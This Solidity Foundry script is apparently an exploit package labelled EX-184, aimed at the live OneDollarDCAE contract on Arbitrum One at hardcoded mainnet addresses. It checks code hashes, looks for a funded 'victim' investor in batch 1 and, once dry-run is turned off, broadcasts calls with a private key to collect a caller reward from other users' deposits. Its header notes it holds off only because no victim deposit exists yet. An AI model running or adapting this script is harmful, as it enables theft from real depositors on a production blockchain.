// SPDX-License-Identifier: MIT
pragma solidity 0.8.28;

interface Vm {
    function envUint(string calldata) external view returns (uint256);
    function envOr(string calldata, uint256) external view returns (uint256);
    function addr(uint256) external view returns (address);
    function startBroadcast(uint256) external;
    function stopBroadcast() external;
}

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
}

struct User {
    uint128 balance;
    uint128 wETH;
    uint64 investAmount;
    uint16 rewardRatio;
    uint64 burnTime;
    uint256 inBatch;
}

interface IOneDollarDCAE {
    function totalUsers() external view returns (uint64);
    function userInfo(address) external view returns (User memory);
    function getUsersInfo(uint256 batchNumber) external view returns (User[] memory);
    function executeInvestment(uint256 batchNumber) external;
    function withdrawWETH() external;
    function burnForFee() external;
}

/// @title EX-184 OneDollarDCAE caller-reward package (Arbitrum One 42161)
/// @notice NO-GO: no funded batch exists at pin/live (totalUsers=2, both balance 0, contract USDC 0);
/// executeInvestment(1) reverts "No funds to invest". A third-party depositor is required and cannot
/// be manufactured permissionlessly: self-funded 1027 USDC round-trip returns only ~$1,021.36 after
/// exit swap (loss >$5.6 + gas) even with max DCAE burn recovery. Default DRY_RUN=1 only preflights;
/// broadcast requires DRY_RUN=0, PRIVATE_KEY from env, and a currently funded batch (victim).
contract Ex184Execute {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    address constant MAIN = 0xA87619dEFaa9b63F5D78eA69a4fBAdEa7341347e;
    address constant USDC = 0xaf88d065e77c8cC2239327C5EDb3A432268e5831;
    address constant WETH = 0x82aF49447D8a07e3bd95BD0d56f35241523fBab1;
    address constant DCAE = 0x0c083720131a22F576815EE6a691C7Ed94E86Ab3;
    address constant ORACLE = 0xf0A358c3Eb979F7EFBb2Fd5F69899eaDaeC97d80;
    bytes32 constant MAIN_CODEHASH = 0x4d04897c9db31714c4dd372e1cb3caa18ba9e4a379777dab4107ccc422cca35f;
    bytes32 constant ORACLE_CODEHASH = 0xc7420e0d0f6e548feae67309436795bac7e6f651625978404c4c282d80c4dbf2;
    bytes32 constant DCAE_CODEHASH = 0x2e9baa88de0e965ec1402dfe2257c62a7aab2e83b0ba7158356126ae06ff4936;

    event Plan(uint256 totalUsers, uint256 batchUsers, uint256 validInvestors, uint256 contractUsdc, bool dryRun, string note);

    function run() external {
        require(block.chainid == 42161, "wrong chain id: need Arbitrum One 42161");
        require(MAIN.codehash == MAIN_CODEHASH, "main codehash changed");
        require(ORACLE.codehash == ORACLE_CODEHASH, "oracle codehash changed");
        require(DCAE.codehash == DCAE_CODEHASH, "DCAE codehash changed");
        bool dryRun = vm.envOr("DRY_RUN", uint256(1)) != 0;
        IOneDollarDCAE main = IOneDollarDCAE(MAIN);
        User[] memory users = main.getUsersInfo(1);
        uint256 valid;
        for (uint256 i; i < users.length; ++i) {
            if (users[i].balance > 0 && users[i].investAmount > 0 && users[i].balance >= users[i].investAmount) ++valid;
        }
        uint256 contractUsdc = IERC20(USDC).balanceOf(MAIN);
        emit Plan(main.totalUsers(), users.length, valid, contractUsdc, dryRun,
            valid == 0 ? "NO-GO: no funded investor in batch 1; victim deposit required" : "funded batch detected; execute caller path");
        if (valid == 0) {
            if (dryRun) return;
            revert("No funded investor in batch 1 (victim required)");
        }
        if (dryRun) return;
        uint256 pk = vm.envUint("PRIVATE_KEY");
        require(pk != 0, "PRIVATE_KEY required");
        address sender = vm.addr(pk);
        vm.startBroadcast(pk);
        main.executeInvestment(1);
        main.withdrawWETH();
        uint256 dcaeBal = IERC20(DCAE).balanceOf(sender);
        if (dcaeBal > 0) {
            IERC20(DCAE).approve(MAIN, type(uint256).max);
            main.burnForFee();
        }
        vm.stopBroadcast();
    }
}
